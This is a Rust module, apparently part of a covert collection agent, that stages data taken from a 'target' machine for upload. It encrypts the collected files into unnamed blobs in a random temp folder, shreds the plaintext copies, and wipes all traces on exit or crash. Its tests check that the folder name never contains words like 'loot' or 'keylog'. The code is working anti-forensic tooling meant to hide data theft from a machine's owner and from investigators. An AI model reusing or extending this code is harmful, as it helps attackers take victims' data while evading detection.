// src/agent/staging.rs
//
// Encrypted-at-rest staging for collected artifacts. Artifacts must never
// SIT in plaintext inside an identifiable folder on the target: collection
// writes into an unnamed timestamped workspace under %TEMP%, everything is
// then sealed into AES-256-GCM blobs (random per-run key, per-blob nonce,
// key lives only in agent memory), the plaintext copies are shredded, and
// the upload decrypts in memory straight onto the TLS wire. After the
// upload - and on every error path via Drop - the blob dir is shredded
// and removed. A crash mid-run leaves only unnamed ciphertext in a random
// temp dir; the blob->name mapping exists solely in memory, so the
// leftovers reveal nothing.
//
// Blob format on disk: [12-byte nonce][ciphertext+tag]. Blob files are
// named s000000, s000001, ... - intentionally content-free.

use aes_gcm::aead::{Aead, KeyInit};
use aes_gcm::{Aes256Gcm, Nonce};
use rand::{rngs::OsRng, RngCore};
use std::fs;
use std::io::Write;
use std::path::{Path, PathBuf};

pub struct Staging {
    dir: PathBuf,
    key: [u8; 32],
    /// (original rel path '/', blob file name, b64 timestamp metadata of
    /// the source file captured at seal time). In-memory only.
    entries: Vec<(String, String, Option<String>)>,
    counter: usize,
}

fn shred(path: &Path) {
    if let Ok(md) = fs::metadata(path) {
        if md.is_file() {
            if let Ok(mut f) = fs::OpenOptions::new().write(true).open(path) {
                let zeros = vec![0u8; md.len() as usize];
                let _ = f.write_all(&zeros);
                let _ = f.sync_all();
            }
        }
    }
    let _ = fs::remove_file(path);
}

impl Staging {
    /// Create the staging dir: %TEMP%/<8 hex millis><8 hex random> - an
    /// unnamed timestamped folder, nothing that says rcm or loot.
    pub fn create() -> Result<Staging, String> {
        let millis = std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .map(|d| d.as_millis() as u64)
            .unwrap_or(0);
        let mut rnd = [0u8; 4];
        OsRng.fill_bytes(&mut rnd);
        let dir = std::env::temp_dir().join(format!("{:08x}{:08x}", millis as u32, u32::from_le_bytes(rnd)));
        fs::create_dir_all(&dir).map_err(|e| format!("staging create {}: {}", dir.display(), e))?;
        let mut key = [0u8; 32];
        OsRng.fill_bytes(&mut key);
        Ok(Staging { dir, key, entries: Vec::new(), counter: 0 })
    }

    /// Plaintext workspace used ONLY during collection. Callers seal
    /// everything and remove this dir before the artifacts rest.
    pub fn work_dir(&self) -> PathBuf {
        self.dir.join("w")
    }

    fn cipher(&self) -> Aes256Gcm {
        Aes256Gcm::new((&self.key).into())
    }

    /// Timestamp metadata (b64 JSON of modified/accessed/created RFC3339)
    /// for the source file, captured before its plaintext copy dies.
    fn meta_b64(path: &Path) -> Option<String> {
        let md = fs::metadata(path).ok()?;
        let mut map = serde_json::Map::new();
        let fmt = |t: std::io::Result<std::time::SystemTime>| -> Option<String> {
            let t = t.ok()?;
            let dt: chrono::DateTime<chrono::Utc> = t.into();
            Some(dt.to_rfc3339())
        };
        if let Some(s) = fmt(md.modified()) {
            map.insert("modified".into(), s.into());
        }
        if let Some(s) = fmt(md.accessed()) {
            map.insert("accessed".into(), s.into());
        }
        if let Some(s) = fmt(md.created()) {
            map.insert("created".into(), s.into());
        }
        use base64::Engine as _;
        Some(base64::engine::general_purpose::STANDARD
            .encode(serde_json::Value::Object(map).to_string()))
    }

    fn seal_bytes_inner(&mut self, orig_rel: &str, data: &[u8], meta: Option<String>) -> Result<(), String> {
        let mut nonce = [0u8; 12];
        OsRng.fill_bytes(&mut nonce);
        let ct = self
            .cipher()
            .encrypt(Nonce::from_slice(&nonce), data)
            .map_err(|_| "staging seal: encrypt failed".to_string())?;
        let name = format!("s{:06}", self.counter);
        self.counter += 1;
        let blob = self.dir.join(&name);
        let mut buf = Vec::with_capacity(12 + ct.len());
        buf.extend_from_slice(&nonce);
        buf.extend_from_slice(&ct);
        fs::write(&blob, &buf).map_err(|e| format!("staging seal {}: {}", blob.display(), e))?;
        self.entries.push((orig_rel.to_string(), name, meta));
        Ok(())
    }

    /// Encrypt a byte blob into the store under the original rel path.
    pub fn seal_bytes(&mut self, orig_rel: &str, data: &[u8]) -> Result<(), String> {
        self.seal_bytes_inner(orig_rel, data, None)
    }

    /// Encrypt a file's contents into the store, then shred the plaintext
    /// copy at `src`.
    pub fn seal_file(&mut self, orig_rel: &str, src: &Path) -> Result<(), String> {
        let data = fs::read(src).map_err(|e| format!("staging read {}: {}", src.display(), e))?;
        let meta = Self::meta_b64(src);
        self.seal_bytes_inner(orig_rel, &data, meta)?;
        shred(src);
        Ok(())
    }

    /// Decrypt a staged blob back into memory (for the TLS upload).
    pub fn open(&self, orig_rel: &str) -> Result<Vec<u8>, String> {
        let (_, name, _) = self
            .entries
            .iter()
            .find(|(r, _, _)| r == orig_rel)
            .ok_or_else(|| format!("staging: unknown entry {orig_rel}"))?;
        let raw = fs::read(self.dir.join(name))
            .map_err(|e| format!("staging open {}: {}", name, e))?;
        if raw.len() < 12 {
            return Err("staging: blob too short".to_string());
        }
        let (n, ct) = raw.split_at(12);
        self.cipher()
            .decrypt(Nonce::from_slice(n), ct)
            .map_err(|_| "staging open: decrypt failed".to_string())
    }

    pub fn entries(&self) -> &[(String, String, Option<String>)] {
        &self.entries
    }

    /// Shred every blob plus anything else left in the dir, then remove
    /// the dir itself. Safe to call repeatedly; also called from Drop.
    pub fn wipe(&self) {
        for (_, name, _) in &self.entries {
            shred(&self.dir.join(name));
        }
        if let Ok(rd) = fs::read_dir(&self.dir) {
            for e in rd.flatten() {
                let p = e.path();
                if p.is_dir() {
                    let _ = fs::remove_dir_all(&p);
                } else {
                    shred(&p);
                }
            }
        }
        let _ = fs::remove_dir_all(&self.dir);
    }
}

impl Drop for Staging {
    fn drop(&mut self) {
        self.wipe();
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn seal_open_roundtrip() {
        let mut s = Staging::create().expect("create");
        s.seal_bytes("files/a.txt", b"hello secret").expect("seal");
        assert_eq!(s.open("files/a.txt").expect("open"), b"hello secret");
        // Blob on disk must not contain the plaintext.
        let (_, name, _) = &s.entries[0];
        let raw = fs::read(s.dir.join(name)).unwrap();
        assert!(!raw.windows(12).any(|w| w == b"hello secret"));
        let dir = s.dir.clone();
        s.wipe();
        assert!(!dir.exists());
    }

    #[test]
    fn unnamed_dir_no_rcm_tokens() {
        let s = Staging::create().expect("create");
        let name = s.dir.file_name().unwrap().to_string_lossy().into_owned();
        assert_eq!(name.len(), 16);
        assert!(name.chars().all(|c| c.is_ascii_hexdigit()));
        assert!(!name.to_lowercase().contains("rcm"));
        assert!(!name.to_lowercase().contains("loot"));
        assert!(!name.to_lowercase().contains("keylog"));
        s.wipe();
    }
}
